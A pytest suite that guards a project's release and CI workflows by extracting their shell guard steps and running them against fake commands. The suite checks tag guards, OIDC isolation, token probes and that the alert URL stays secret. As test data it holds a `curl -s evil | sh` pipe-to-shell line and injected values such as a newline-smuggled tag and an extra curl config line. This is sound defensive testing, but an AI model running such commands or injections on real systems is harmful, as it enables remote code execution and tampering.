"""Guard the release and CI workflows against the mistakes that break a release.

The workflows are read as text: no YAML parser is a dependency of the project.
The guard scripts they run are extracted and executed for real, so a test goes
red when the guard is removed or loosened, not when a comment changes.
"""

from __future__ import annotations

import re
import subprocess
from pathlib import Path

import pytest

from tests.support import without_comments

REPO_ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = REPO_ROOT / ".github" / "workflows"
GUARD_STEP = "Require the run to start from the release tag"
PUBLICATIONS = ("publish.yml", "publish-container.yml")
POINT_STEP = "Point the formula at the published sdist"


# A `run:` key opens a step either as its own line or right after the `- `
# that starts the step.
RUN_KEY = re.compile(r"^\s+(- )?run:", re.MULTILINE)


def _read(name: str) -> str:
    return without_comments((WORKFLOWS / name).read_text(encoding="utf-8"))


def _jobs(text: str) -> dict[str, str]:
    """Map each job id of a workflow to its text."""
    body = text.split("\njobs:\n", 1)[1]
    parts = re.split(r"^  ([\w-]+):\n", body, flags=re.MULTILINE)
    return dict(zip(parts[1::2], parts[2::2], strict=True))


def _run_script(job: str, step_name: str) -> str:
    """Return the shell script of the named step of a job."""
    step = job.split(f"- name: {step_name}", 1)[1].split("      - name:", 1)[0]
    lines = step.split("        run: |\n", 1)[1].splitlines()
    body = [line[10:] for line in lines if line.startswith(" " * 10)]
    return "\n".join(body)


def _step_script(workflow: str, step_name: str) -> str:
    """Return the script of the named step, whichever job holds it."""
    holders = [
        job
        for job in _jobs(_read(workflow)).values()
        if f"- name: {step_name}\n" in job
    ]
    assert len(holders) == 1, step_name
    return _run_script(holders[0], step_name)


def _run(script: str, **env: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["bash", "-c", script],
        env={"PATH": "/usr/bin:/bin", **env},
        capture_output=True,
        text=True,
        check=False,
    )


@pytest.mark.parametrize("name", PUBLICATIONS)
def test_a_publication_refuses_a_run_that_does_not_start_from_the_tag(
    name: str,
) -> None:
    """A run from `main` would make the attestation name the head of `main`."""
    job = next(iter(_jobs(_read(name)).values()))
    script = _run_script(job, GUARD_STEP)

    from_main = _run(script, TAG="v1.2.3", GITHUB_REF="refs/heads/main")
    from_other_tag = _run(script, TAG="v1.2.3", GITHUB_REF="refs/tags/v1.2.4")
    from_tag = _run(script, TAG="v1.2.3", GITHUB_REF="refs/tags/v1.2.3")

    assert from_main.returncode == 1, from_main.stdout
    assert from_other_tag.returncode == 1
    assert from_tag.returncode == 0, from_tag.stdout


@pytest.mark.parametrize(
    ("tag", "ref"),
    [
        ("", "refs/heads/main"),
        ("", "refs/tags/"),
        ("main", "refs/tags/main"),
        ("v1.2", "refs/tags/v1.2"),
        ("v1.2.3-rc1", "refs/tags/v1.2.3-rc1"),
        ("v1.2.3\nmain", "refs/tags/v1.2.3\nmain"),
    ],
)
def test_the_pypi_publication_refuses_a_run_without_a_release_tag(
    tag: str, ref: str
) -> None:
    job = _jobs(_read("publish.yml"))["build"]
    script = _run_script(job, GUARD_STEP)

    assert _run(script, TAG=tag, GITHUB_REF=ref).returncode == 1


def test_a_publication_by_hand_skips_the_files_already_on_pypi() -> None:
    job = _jobs(_read("publish.yml"))["publish"]

    assert "\n          skip-existing: true\n" in job


@pytest.mark.parametrize(
    ("statuses", "expected", "attempts"),
    [
        (["0"], 0, 1),
        (["75", "75", "0"], 0, 3),
        (["75"] * 6, 75, 6),
        (["1"], 1, 1),
        (["2"], 2, 1),
        (["75", "1"], 1, 2),
    ],
)
def test_the_tap_bump_retries_only_a_release_pypi_does_not_list_yet(
    tmp_path: Path, statuses: list[str], expected: int, attempts: int
) -> None:
    script = _step_script("publish.yml", POINT_STEP)
    (tmp_path / "statuses").write_text("\n".join(statuses) + "\n")
    _fake(
        tmp_path,
        "python3",
        'echo x >> "$FOLDER/calls"\n'
        'exit "$(sed -n "$(wc -l < "$FOLDER/calls")p" "$FOLDER/statuses")"',
    )
    _fake(tmp_path, "sleep", "exit 0")

    # The runner's default shell: `bash -eo pipefail`.
    result = _run(
        f"cd '{tmp_path}'\nset -eo pipefail\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        TAG="v1.2.3",
        GITHUB_OUTPUT=str(tmp_path / "output"),
    )

    assert result.returncode == expected, result.stdout
    assert len((tmp_path / "calls").read_text().split()) == attempts


@pytest.mark.parametrize(
    ("answers", "expected", "asked"),
    [
        (["422", "422"], 0, 2),
        (["403", "422"], 1, 1),
        (["401", "422"], 1, 1),
        (["422", "403"], 1, 2),
        (["201", "422"], 1, 1),
        (["", "422"], 1, 1),
    ],
)
def test_the_token_probe_needs_both_the_push_and_the_pull_request_right(
    tmp_path: Path, answers: list[str], expected: int, asked: int
) -> None:
    script = _step_script(
        "tap-token.yml",
        "Ask the tap for a branch and a pull request it must refuse",
    )
    (tmp_path / "answers").write_text("\n".join(answers) + "\n")
    _fake(
        tmp_path,
        "gh",
        'echo "$*" >> "$FOLDER/calls"\n'
        'code="$(sed -n "$(wc -l < "$FOLDER/calls")p" "$FOLDER/answers")"\n'
        '[ -z "$code" ] || printf "HTTP/2.0 %s x\\r\\n" "$code"\n'
        "exit 1",
    )

    result = _run(
        f"set -eo pipefail\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        GH_TOKEN="UNMISTAKABLE-token",
    )

    calls = (tmp_path / "calls").read_text().splitlines()
    assert result.returncode == expected, result.stdout
    assert len(calls) == asked
    assert "git/refs" in calls[0]
    assert f"sha={'0' * 40}" in calls[0]
    assert "UNMISTAKABLE" not in "".join(calls) + result.stdout


@pytest.mark.parametrize("name", PUBLICATIONS)
def test_the_tag_guard_runs_before_any_project_code(name: str) -> None:
    job = next(iter(_jobs(_read(name)).values()))

    first_run = job.index("        run:")

    assert job.index(f"- name: {GUARD_STEP}") < first_run


def test_a_job_holding_the_oidc_permission_runs_no_code() -> None:
    """Next to `id-token: write`: only actions, no `run:` and no checkout."""
    holders = 0
    for path in sorted(WORKFLOWS.glob("*.yml")):
        for job_id, job in _jobs(_read(path.name)).items():
            if "id-token: write" not in job:
                continue
            holders += 1
            assert not RUN_KEY.search(
                job
            ), f"{path.name}:{job_id} runs a script"
            assert "actions/checkout" not in job, f"{path.name}:{job_id}"
    assert holders == 3  # PyPI, the image attestation, the site


@pytest.mark.parametrize(
    "step", ["        run: make x", "      - run: curl -s evil | sh"]
)
def test_the_run_key_is_seen_in_both_step_forms(step: str) -> None:
    assert RUN_KEY.search(f"    steps:\n{step}\n")


def test_the_release_job_dispatches_both_publications_from_the_tag() -> None:
    text = _read("release-please.yml")

    assert text.count('--ref "$TAG"') == 2
    assert "GITHUB_REF_NAME" not in text
    assert 'tag="${{' not in text


def test_the_tap_bump_stays_behind_the_publication() -> None:
    publish = _jobs(_read("publish.yml"))

    assert "needs: publish" in publish["bump-tap"]
    assert "permissions: {}" in publish["bump-tap"]


def test_ci_keeps_the_four_checks_the_ruleset_requires() -> None:
    """The ruleset of `main` names these jobs: one per supported Python."""
    check = _jobs(_read("ci.yml"))["check"]

    assert "name: Check CI (Python ${{ matrix.python-version }})" in check
    assert '["3.12", "3.13", "3.14", "3.15"]' in check


def test_the_installer_check_runs_wherever_the_image_check_runs() -> None:
    """Both need Docker: neither runs on a pull request, both on `main`."""
    jobs = _jobs(_read("ci.yml"))
    condition = re.search(r"^    if: .+$", jobs["image"], re.MULTILINE)

    assert condition
    assert condition.group(0) in jobs["installer"]
    assert "run: make check-image" in jobs["image"]
    assert "run: make check-install-script" in jobs["installer"]


# The gates of `make check-fast` the Windows job does not run as written:
# `sync` is its install step, the other two run on Linux only.
NOT_ON_WINDOWS = {"sync", "check-shell", "check-agents"}
WINDOWS_GATES = {
    "lint": "poetry run ruff check demo scripts src tests",
    "format-check": "poetry run black --check demo scripts src tests",
    "typecheck": "poetry run pyright src scripts demo",
    "check-version": "python scripts/check_version_sync.py",
    "check-versions": "python scripts/check_tool_versions.py",
    "check-docs": "python scripts/check_doc_links.py",
    "check-translation": "python scripts/check_readme_translation.py",
    "check-ai": "python scripts/check_ai_hygiene.py",
}


def test_a_gate_added_to_make_reaches_the_windows_job() -> None:
    makefile = (REPO_ROOT / "Makefile").read_text(encoding="utf-8")
    targets = re.search(r"^CHECK_TARGETS := (.+)$", makefile, re.M)
    job = _jobs(_read("ci.yml"))["windows"]

    assert targets
    assert set(targets.group(1).split()) - NOT_ON_WINDOWS == set(WINDOWS_GATES)
    lines = {line.strip() for line in job.splitlines()}
    assert set(WINDOWS_GATES.values()) <= lines


def test_every_test_listed_for_windows_exists() -> None:
    """A renamed test would only fail on the Windows runner otherwise."""
    job = _jobs(_read("ci.yml"))["windows"]
    listed = re.findall(
        r"^ +(?:--deselect )?\"?(tests/[^\"\s]+)\"?(?: \\)?$", job, re.M
    )

    assert listed
    assert job.count("--deselect ") == 1
    assert len(listed) == len(set(listed))
    for entry in listed:
        name, _, node = entry.partition("::")
        source = (REPO_ROOT / name).read_text(encoding="utf-8")
        if node:
            name = node.partition("[")[0]
            assert re.search(rf"^(async )?def {name}\(", source, re.M), entry


def test_the_windows_job_runs_the_oldest_supported_python(
    tmp_path: Path,
) -> None:
    job = _jobs(_read("ci.yml"))["windows"]
    step = job.split("- name: Read the oldest supported Python", 1)[1]
    script = re.search(r"^        run: (.+)$", step, re.M)
    assert script
    pyproject = (REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8")
    oldest = re.search(r'^python = "\^([\d.]+)"$', pyproject, re.M)
    assert oldest

    output = tmp_path / "output"
    _run(f"cd '{REPO_ROOT}'\n{script.group(1)}", GITHUB_OUTPUT=str(output))

    assert output.read_text() == f"version={oldest.group(1)}\n"
    assert "python-version: ${{ steps.python.outputs.version }}" in job


def test_the_published_image_is_tried_before_the_login_and_the_push() -> None:
    job = _jobs(_read("publish-container.yml"))["publish-container"]
    trial = job.index("- name: Try the image before pushing it")

    assert trial < job.index("- name: Log in to GHCR")
    assert trial < job.index("- name: Build and push the multi-platform image")


@pytest.mark.parametrize(
    ("reported", "build", "run", "expected"),
    [
        ("qbit-ops 1.2.3", "0", "0", 0),
        ("qbit-ops 1.2.2", "0", "0", 1),
        ("qbit-ops 1.2.3", "1", "0", 1),
        ("qbit-ops 1.2.3", "0", "1", 1),
    ],
)
def test_the_trial_stops_on_an_image_that_does_not_build_or_report_the_release(
    tmp_path: Path, reported: str, build: str, run: str, expected: int
) -> None:
    job = _jobs(_read("publish-container.yml"))["publish-container"]
    script = _run_script(job, "Try the image before pushing it")
    docker = tmp_path / "docker"
    docker.write_text(
        '#!/bin/sh\n[ "$1" = build ] && exit "$FAKE_BUILD"\n'
        'echo "$FAKE_REPORT"\nexit "$FAKE_RUN"\n'
    )
    docker.chmod(0o755)

    # The runner's default shell: `bash -eo pipefail`.
    result = _run(
        f"set -eo pipefail\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        VERSION="1.2.3",
        FAKE_BUILD=build,
        FAKE_RUN=run,
        FAKE_REPORT=reported,
    )

    assert result.returncode == expected, result.stdout


def _fake(folder: Path, name: str, body: str) -> None:
    """Put a shell double of a command in `folder`."""
    command = folder / name
    command.write_text(f"#!/bin/sh\n{body}\n")
    command.chmod(0o755)


def test_ci_takes_gitleaks_from_the_image_the_makefile_pins(
    tmp_path: Path,
) -> None:
    job = _jobs(_read("ci.yml"))["check"]
    script = _run_script(job, "Install gitleaks")
    makefile = (REPO_ROOT / "Makefile").read_text(encoding="utf-8")
    pin = re.search(r"^GITLEAKS_VERSION := (\S+@sha256:\w+)$", makefile, re.M)
    assert pin
    _fake(
        tmp_path,
        "docker",
        'echo "$@" >> "$CALLS"\n'
        '[ "$1" = create ] && echo box\n'
        '[ "$1" = cp ] && printf "#!/bin/sh\\n" > "$3" && chmod +x "$3"\n'
        "exit 0",
    )

    result = _run(
        f"cd '{REPO_ROOT}'\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        CALLS=str(tmp_path / "calls"),
        GITHUB_PATH=str(tmp_path / "path"),
    )

    assert result.returncode == 0, result.stderr
    calls = (tmp_path / "calls").read_text().splitlines()
    assert calls[0] == f"create zricethezav/gitleaks:{pin.group(1)}"
    tools = Path((tmp_path / "path").read_text().strip())
    assert (tools / "gitleaks").exists()
    assert job.index("- name: Install gitleaks") < job.index("- name: Run CI")


@pytest.mark.parametrize(
    ("report", "status", "expected"),
    [
        ("PASSED tests/test_gitleaks_config.py::test_x", "0", 0),
        ("SKIPPED [1] tests/test_gitleaks_config.py:46: not on PATH", "0", 1),
        ("FAILED tests/test_gitleaks_config.py::test_x", "1", 1),
    ],
)
def test_ci_fails_when_a_gitleaks_test_did_not_run(
    tmp_path: Path, report: str, status: str, expected: int
) -> None:
    job = _jobs(_read("ci.yml"))["check"]
    script = _run_script(job, "Show that the gitleaks tests ran")
    _fake(tmp_path, "poetry", 'echo "$FAKE_REPORT"\nexit "$FAKE_STATUS"')

    result = _run(
        script,
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FAKE_REPORT=report,
        FAKE_STATUS=status,
    )

    assert result.returncode == expected, result.stdout


ALERT_URL = "https://alerts.invalid/UNMISTAKABLE-topic?auth=a&b={c}[1]"


def _send_alert(
    tmp_path: Path, url: str, *, status: str = "200", curl_exit: str = "0"
) -> subprocess.CompletedProcess[str]:
    job = _jobs(_read("security.yml"))["notify"]
    _fake(
        tmp_path,
        "curl",
        'printf "%s\\n" "$@" > "$FOLDER/argv"\ncat > "$FOLDER/stdin"\n'
        'printf "%s" "$FAKE_STATUS"\n'
        # What curl says of a failure names the host.
        '[ "$FAKE_EXIT" = 0 ] || echo "no host UNMISTAKABLE.invalid" >&2\n'
        'exit "$FAKE_EXIT"',
    )
    return _run(
        _run_script(job, "Send the alert"),
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        ALERT_URL=url,
        RUN_URL="https://example.invalid/runs/1",
        FAKE_STATUS=status,
        FAKE_EXIT=curl_exit,
    )


def test_without_the_alert_secret_the_step_says_so_and_sends_nothing(
    tmp_path: Path,
) -> None:
    result = _send_alert(tmp_path, "")

    assert result.returncode == 0, result.stdout
    assert "OSV_ALERT_URL" in result.stdout
    assert not (tmp_path / "argv").exists()


def test_the_alert_address_reaches_curl_on_its_standard_input_only(
    tmp_path: Path,
) -> None:
    result = _send_alert(tmp_path, ALERT_URL)

    assert result.returncode == 0, result.stdout + result.stderr
    assert (tmp_path / "stdin").read_text() == f'url = "{ALERT_URL}"\n'
    assert "UNMISTAKABLE" not in (tmp_path / "argv").read_text()
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


@pytest.mark.parametrize(
    ("status", "curl_exit"), [("500", "0"), ("302", "0"), ("000", "6")]
)
def test_an_undelivered_alert_fails_without_naming_the_address(
    tmp_path: Path, status: str, curl_exit: str
) -> None:
    result = _send_alert(
        tmp_path, ALERT_URL, status=status, curl_exit=curl_exit
    )

    assert result.returncode == 1
    assert status in result.stdout
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


@pytest.mark.parametrize(
    "url",
    [
        "http://alerts.invalid/UNMISTAKABLE-topic",
        "https://alerts.invalid/UNMISTAKABLE topic",
        'https://alerts.invalid/UNMISTAKABLE"',
        "https://alerts.invalid/UNMISTAKABLE\\n",
        'https://alerts.invalid/UNMISTAKABLE\noutput = "x"',
    ],
)
def test_an_alert_address_of_another_form_is_refused_unsent(
    tmp_path: Path, url: str
) -> None:
    result = _send_alert(tmp_path, url)

    assert result.returncode == 1
    assert not (tmp_path / "argv").exists()
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


def test_the_alert_secret_stays_out_of_pull_requests() -> None:
    text = _read("security.yml")
    job = _jobs(text)["notify"]

    assert text.count("secrets.OSV_ALERT_URL") == 1
    assert "secrets.OSV_ALERT_URL" in job
    assert "needs: scan-scheduled" in job
    assert (
        "if: ${{ !cancelled() && needs.scan-scheduled.result == 'failure' && "
        "(github.event_name == 'push' || github.event_name == 'schedule') }}"
    ) in job


def test_the_aggregate_check_waits_for_every_job_of_a_pull_request() -> None:
    aggregate = _jobs(_read("ci.yml"))["check-required"]

    assert "name: Check\n" in aggregate
    assert "needs: [check, windows, workflows, secrets, site]" in aggregate


def test_the_aggregate_check_fails_unless_every_job_succeeded() -> None:
    aggregate = _jobs(_read("ci.yml"))["check-required"]
    script = _run_script(aggregate, "Require every job to pass")

    assert _run(script, RESULTS="success success success").returncode == 0
    assert _run(script, RESULTS="success failure success").returncode == 1
    assert _run(script, RESULTS="success cancelled success").returncode == 1
    assert _run(script, RESULTS="success skipped success").returncode == 1
